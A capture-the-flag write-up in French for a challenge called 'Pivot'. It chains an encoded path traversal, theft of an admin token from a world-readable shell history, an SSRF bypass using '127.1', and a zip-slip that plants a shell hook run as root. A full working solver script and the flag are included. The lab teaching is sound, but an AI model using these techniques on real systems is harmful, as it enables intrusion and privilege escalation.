# Pivot — Misc (id 98)

> You said you can hack into any system, right?
> Prove it.
>
> **Author:** t4k1

Le challenge est classé `misc`, de type `docker`, avec pour tags `zip-slip`, `path-traversal` et `ssrf`. On se connecte en TLS sur un service qui n'est rien d'autre qu'un petit menu texte :

```text
+-------------+
|  P I V O T  |
+-------------+

commands:
  read <path>    read a file from files/
  fetch <url>    fetch a url
  exit
```

Deux fonctionnalités seulement, donc deux pistes à creuser. On va vite voir qu'elles se combinent avec une boucle de sauvegarde qui tourne en root en arrière-plan.

## Le filtre de `read` et son ordre malheureux

Premiers essais pour sonder la commande `read` :

```text
> read /etc/passwd
[-] absolute paths are not allowed
> read ../etc/passwd
[*] reading files/etc/passwd
[-] not found
```

Les chemins absolus sont refusés, et les `../` disparaissent du chemin — le message `files/etc/passwd` montre que la chaîne passée a été amputée. Sur le moment on pourrait croire le path traversal bloqué. En réussissant à lire le code source de l'application via une variante encodée, on comprend pourquoi cette conclusion était prématurée :

```python
path = unquote(path.replace("../", ""))
with open("/opt/app/files/" + path, "rb") as f:
    ...
```

Le `replace("../", "")` s'applique **avant** le `unquote()`. Tout ce qu'on envoie sous forme encodée échappe donc au filtre puis se retrouve décodé juste avant l'ouverture du fichier. Il suffit d'envoyer `..%2f` (ou `%2e%2e%2f`) :

```text
> read ..%2f..%2f..%2fetc%2fpasswd
[*] reading files/../../../etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
app:x:1002:1002::/opt/app:/usr/sbin/nologin
```

Le répertoire de travail est `/opt/app` et le préfixe utilisé est `/opt/app/files/`. Trois remontées `../../../` suffisent donc pour revenir à `/` et lire n'importe quel fichier accessible au processus.

## Lire le code de l'application et le démarrage du conteneur

Pour savoir quel programme tourne, on lit `/proc/self/cmdline` par le même chemin :

```text
> read ..%2f..%2f..%2fproc%2fself%2fcmdline
[*] reading files/../../../proc/self/cmdline
python3 /opt/app/app.py
```

Puis `/opt/app/app.py`, qui contient notamment :

```python
BASE = "/opt/app/files/"
...
def do_read(path):
    if path.startswith("/"):
        say("[-] absolute paths are not allowed")
        return
    path = unquote(path.replace("../", ""))
    ...
```

Le même fichier révèle la fonction `do_fetch()` :

```python
host = urlsplit(url).hostname or ""
if host in ("localhost", "127.0.0.1"):
    say("[-] blocked: no localhost allowed")
    return
p = subprocess.run(["curl", "-sSi", "--max-time", "2",
                    "--proto", "=http,gopher", "--url", url], ...)
```

Le SSRF est donc « protégé » par une liste noire de deux chaînes exactes uniquement. On garde ça de côté et on va voir ce que raconte le script de démarrage, lisible par tous dans `/entrypoint.sh` :

```text
> read ..%2f..%2f..%2fentrypoint.sh
```

```sh
TOKEN=$(od -An -N16 -tx1 /dev/urandom | tr -d ' \n')
PORT=$((8000 + $(od -An -N2 -tu2 /dev/urandom | tr -d ' ') % 1000))

mkdir -p /var/lib/backup/inbox
chmod 1733 /var/lib/backup/inbox
...
cat > /home/sysadmin/.bash_history <<HIST
ls
cd /opt/admin
export ADMIN_TOKEN=$TOKEN
uvicorn admin:app --host 127.0.0.1 --port \$((8000 + RANDOM % 1000)) &
...
HIST
chmod 644 /home/sysadmin/.bash_history
...
env -i PATH=/usr/bin:/bin HOME=/home/sysadmin ADMIN_TOKEN=$TOKEN \
    setpriv --reuid=sysadmin --regid=sysadmin --init-groups \
    python3 -m uvicorn admin:app --app-dir /opt/admin --host 127.0.0.1 --port $PORT --log-level critical &
(while true; do python3 /opt/backup/restore.py || true; sleep 15; done) &
```

Trois informations essentielles se dégagent. D'abord, un panneau d'administration écoute uniquement sur `127.0.0.1`, sur un port aléatoire entre 8000 et 8999, sous l'utilisateur `sysadmin` (uid 1001). Ensuite, son token est écrit dans `/home/sysadmin/.bash_history`, dont les permissions sont `644`, donc lisible par l'utilisateur `app`. Enfin, une boucle tournant en **root** exécute `/opt/backup/restore.py` toutes les 15 secondes.

On lit l'historique pour récupérer le token :

```text
> read ..%2f..%2f..%2fhome%2fsysadmin%2f.bash_history
...
export ADMIN_TOKEN=...
```

Et on trouve le port effectif dans `/proc/net/tcp` :

```text
> read ..%2f..%2f..%2fproc%2fnet%2ftcp
...
1: 0100007F:2028 00000000:0000 0A ... uid 1001
```

La ligne en état `0A` (LISTEN) sur `0100007F` correspond à `127.0.0.1` en little-endian. Le port `2028` en hexadécimal vaut `8232` en décimal. Il change à chaque instance — sur une autre instance on a par exemple vu `0x1f4a`, soit 8010. On peut aussi confirmer via `/proc/<pid>/cmdline`, où apparaît `--port 8232`.

## Contourner la liste noire du SSRF

Le filtre compare le hostname à `localhost` ou `127.0.0.1`. Mais `curl` accepte plusieurs écritures de l'adresse loopback qui ne correspondent pas à ces chaînes : `127.1` (forme courte), `0x7f000001` ou encore `2130706433` (entier décimal). Toutes pointent vers `127.0.0.1` tout en passant le filtre.

```text
> fetch http://127.1:8232/
[*] fetching http://127.1:8232/
HTTP/1.1 200 OK
server: uvicorn
content-type: application/json

{"service":"admin panel"}
```

On récupère ensuite la spécification OpenAPI :

```text
> fetch http://127.1:8232/openapi.json
```

L'application est un service FastAPI avec :

- `GET /` → `{"service":"admin panel"}`
- `GET /health`
- `GET /upload?token=<ADMIN_TOKEN>&name=<nom>&data=<base64>`

Le paramètre `token` est obligatoire, et `data` doit être du base64 valide. On le vérifie facilement :

```text
> fetch http://127.1:8232/upload?token=wrong&name=x&data=aGVsbG8=
HTTP/1.1 403 Forbidden
{"detail":"bad token"}

> fetch http://127.1:8232/upload?token=<ADMIN_TOKEN>&name=x&data=aGVsbG8=
HTTP/1.1 400 Bad Request
{"detail":"data must be base64"}
```

Le message `data must be base64` est un peu surprenant pour `aGVsbG8=` qui est du base64 valide ; le endpoint attend sans doute une archive ou un format plus précis, ce que confirme la lecture du script de restauration.

## Zip-slip et hook exécuté en root

On lit `/opt/backup/restore.py` via le path traversal :

```python
INBOX = "/var/lib/backup/inbox"
RESTORE = "/var/lib/backup/restore"
HOOKS = "/var/lib/backup/hooks"

for name in sorted(os.listdir(INBOX)):
    path = os.path.join(INBOX, name)
    try:
        with zipfile.ZipFile(path) as z:
            for entry in z.namelist():
                if entry.endswith("/"):
                    continue
                dest = os.path.join(RESTORE, entry)
                os.makedirs(os.path.dirname(dest), exist_ok=True)
                with open(dest, "wb") as f:
                    f.write(z.read(entry))
    except (zipfile.BadZipFile, OSError):
        pass
    os.remove(path)

for hook in sorted(os.listdir(HOOKS)):
    path = os.path.join(HOOKS, hook)
    if hook.endswith(".sh"):
        subprocess.run(["sh", path], ...)
```

Deux faiblesses s'enchaînent parfaitement. D'une part, `os.path.join(RESTORE, entry)` n'est pas normalisé : une entrée ZIP nommée `../hooks/pwn.sh` est extraite vers `/var/lib/backup/restore/../hooks/pwn.sh`, soit `/var/lib/backup/hooks/pwn.sh`. C'est un classique zip-slip. D'autre part, juste après l'extraction, le script exécute en root tous les fichiers `.sh` présents dans `/var/lib/backup/hooks`.

L'exploitation consiste donc à construire un ZIP contenant un script qui copie le flag root vers un fichier lisible par l'utilisateur `app` :

```python
hook = """#!/bin/sh
cp /root/flag.txt /opt/app/files/agent_g_flag.txt 2>/dev/null
chmod 644 /opt/app/files/agent_g_flag.txt 2>/dev/null
"""

zbuf = io.BytesIO()
with zipfile.ZipFile(zbuf, "w") as z:
    z.writestr("../hooks/agent_g_pwn.sh", hook)
zip_b64 = base64.b64encode(zbuf.getvalue()).decode()
```

On envoie l'archive via le panneau d'administration, lui-même joint à travers la SSRF :

```python
params = urllib.parse.urlencode({
    "token": ADMIN_TOKEN,
    "name": "agent_g.zip",
    "data": zip_b64,
})
c.cmd("fetch http://127.1:%d/upload?%s" % (admin_port, params))
```

La réponse confirme l'enregistrement :

```json
{"saved":"agent_g.zip","note":"restored on the next backup run"}
```

Il reste à attendre au plus 15 secondes, le temps que la boucle root passe dans `restore.py` et exécute le hook. On relit ensuite le fichier copié :

```text
> read ..%2f..%2f..%2fopt%2fapp%2ffiles%2fagent_g_flag.txt

== /root/flag.txt
shellmates{r34d_f3tch_p1v0t_z1p_sl1p_r00t}
```

## Le script complet

Le solveur automatise toute la chaîne : connexion TLS, récupération du token dans l'historique, recherche du port de l'admin dans `/proc/net/tcp`, fabrication du ZIP zip-slip, envoi par le SSRF et relecture périodique du fichier exfiltré.

```python
#!/usr/bin/env python3
"""
Pivot (misc, id 98) — solveur automatique.

Enchaînement :
  1. Path traversal dans `read` : le filtre fait `path.replace("../", "")` PUIS
     `unquote(path)`. On envoie ..%2f..%2f..%2f... -> après remplacement il ne
     reste rien à supprimer, puis unquote transforme %2f en /, d'où une remontée
     de /opt/app/files/ vers /.
  2. On lit /home/sysadmin/.bash_history (644) qui contient ADMIN_TOKEN=...
  3. On lit /proc/net/tcp pour trouver le port d'écoute 127.0.0.1 de l'admin
     (uvicorn, uid 1001), par ex. 0x2028 = 8232.
  4. SSRF dans `fetch` : le filtre n'interdit que les hôtes "localhost" et
     "127.0.0.1". `127.1` (ou 0x7f000001, 2130706433) pointe pourtant sur
     loopback et passe.
  5. On POST (via GET curl) /upload?token=...&name=...&data=<zip b64> sur
     l'admin. Le ZIP contient une entrée `../hooks/pwn.sh` : zip-slip qui écrit
     dans /var/lib/backup/hooks. restore.py, lancé en root toutes les 15 s,
     extrait l'archive puis exécute les .sh du dossier hooks en root.
  6. Le hook copie /root/flag.txt vers /opt/app/files/<fichier lisible> et le
     script le relit via le path traversal.

Usage :
  python3 solve.py <host>          (host fourni par docker_status, port TLS 443)
  HOST=... python3 solve.py
"""
import base64
import io
import os
import random
import re
import socket
import ssl
import string
import sys
import time
import urllib.parse
import zipfile

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("HOST", "")
if not HOST:
    raise SystemExit("Usage: solve.py <host>  (ou HOST=... solve.py)")

PORT = 443


class PivotClient:
    def __init__(self, host, port=443):
        ctx = ssl.create_default_context()
        self.sock = ctx.wrap_socket(socket.create_connection((host, port), timeout=15), server_hostname=host)
        self.sock.settimeout(0.5)
        self.buf = b""
        self._read_until(b"> ")

    def _read_until(self, marker=b"> "):
        while not self.buf.endswith(marker):
            try:
                chunk = self.sock.recv(65536)
                if not chunk:
                    break
                self.buf += chunk
            except socket.timeout:
                if self.buf.endswith(marker):
                    break
                # si le prompt n'arrive pas, on rend ce qu'on a au bout de quelques essais
                if len(self.buf) > 0 and not marker:
                    break
                continue
        data, self.buf = self.buf, b""
        return data

    def cmd(self, line):
        self.sock.sendall((line + "\n").encode())
        time.sleep(0.05)
        return self._read_until(b"> ").decode(errors="replace")

    def read(self, rel_to_files):
        return self.cmd("read " + rel_to_files)

    def close(self):
        self.sock.close()


TRAV = "..%2f" * 3  # /opt/app/files/ + ../../../ = /


def main():
    print("[*] Connexion à", HOST)
    c = PivotClient(HOST, PORT)

    # 1. Token admin dans l'historique bash
    hist = c.read(TRAV + "home%2fsysadmin%2f.bash_history")
    m = re.search(r"ADMIN_TOKEN=([0-9a-fA-F]+)", hist)
    if not m:
        print(hist)
        raise SystemExit("ADMIN_TOKEN introuvable")
    token = m.group(1)
    print("[+] ADMIN_TOKEN =", token)

    # 2. Port interne de l'admin panel via /proc/net/tcp
    tcp = c.read(TRAV + "proc%2fnet%2ftcp")
    ports = []
    for line in tcp.splitlines():
        parts = line.split()
        if len(parts) > 3 and parts[3] == "0A":  # LISTEN
            local = parts[1]  # ex: 0100007F:2028
            if ":" in local:
                ip_hex, port_hex = local.split(":")
                port = int(port_hex, 16)
                if ip_hex == "0100007F" and port != 1337:
                    ports.append(port)
    if not ports:
        print(tcp)
        raise SystemExit("Port admin introuvable")
    admin_port = ports[0]
    print("[+] admin panel sur 127.0.0.1:%d (port hex %04x)" % (admin_port, admin_port))

    # 3. ZIP zip-slip -> /var/lib/backup/hooks/*.sh exécuté en root
    suffix = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    out_name = f"agent_g_flag_{suffix}.txt"
    hook = f"""#!/bin/sh
cp /root/flag.txt /opt/app/files/{out_name} 2>/dev/null
chmod 644 /opt/app/files/{out_name} 2>/dev/null
"""
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w", compression=zipfile.ZIP_DEFLATED) as z:
        z.writestr("../hooks/agent_g_pwn.sh", hook)
    zip_b64 = base64.b64encode(zbuf.getvalue()).decode()

    params = urllib.parse.urlencode({
        "token": token,
        "name": f"agent_g_{suffix}.zip",
        "data": zip_b64,
    })
    url = f"http://127.1:{admin_port}/upload?{params}"
    resp = c.cmd("fetch " + url)
    print("[*] Upload via SSRF :", resp.strip().splitlines()[-1][:200])
    time.sleep(1)

    # 4. Attente du passage de restore.py (toutes les 15 s) puis lecture
    flag = None
    for i in range(25):
        content = c.read(TRAV + "opt%2fapp%2ffiles%2f" + out_name)
        m = re.search(r"shellmates\{[^}]+\}", content)
        if m:
            flag = m.group(0)
            break
        if "not found" not in content and "reading files" in content:
            # contenu inattendu mais peut-être encore en cours
            pass
        time.sleep(1.5)

    c.close()
    if flag:
        print("\nFLAG:", flag)
    else:
        raise SystemExit("[-] Le hook n'a pas encore produit le flag (relancer).")


if __name__ == "__main__":
    main()
```

Usage :

```bash
python3 challenges/misc/pivot/solve.py <host_de_l_instance>
```

## Le flag

```text
shellmates{r34d_f3tch_p1v0t_z1p_sl1p_r00t}
```
